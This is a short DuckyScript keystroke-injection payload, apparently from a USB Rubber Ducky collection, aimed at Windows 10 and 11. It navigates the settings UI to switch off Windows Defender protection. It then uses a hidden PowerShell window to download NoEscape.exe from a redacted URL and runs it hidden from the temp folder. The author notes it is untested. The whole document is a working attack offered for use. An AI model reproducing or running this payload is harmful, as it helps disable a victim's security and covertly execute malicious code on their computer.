# Payload: Download and run NoEscape.exe

### Date 01-02-2022

### Target : Windows 10 And Windows 11

**Note: This has _not_ been tested _yet_.**

I'm just going off what I know and other scripts.

```
REM Disable Windows Defender
DELAY 1000
GUI 
DELAY 500
STRING virus & threat protection
ENTER
DELAY 3000
TAB
REPEAT 3
DELAY 200
ENTER
DELAY 200
SPACE 
DELAY 3000
ALT y
REM Download NoEscape.exe
DELAY 1000
GUI r
DELAY 300
STRING powershell.exe -w hidden -c "cd %tmp%; Invoke-WebRequest '[url]' -OutFile NoEscape.exe; exit"
REM Run NoEscape.exe
DELAY 1000
GUI r
DELAY 300
STRING cmd.exe -w hidden -c "cd %tmp% && .\NoEscape.exe && exit"
```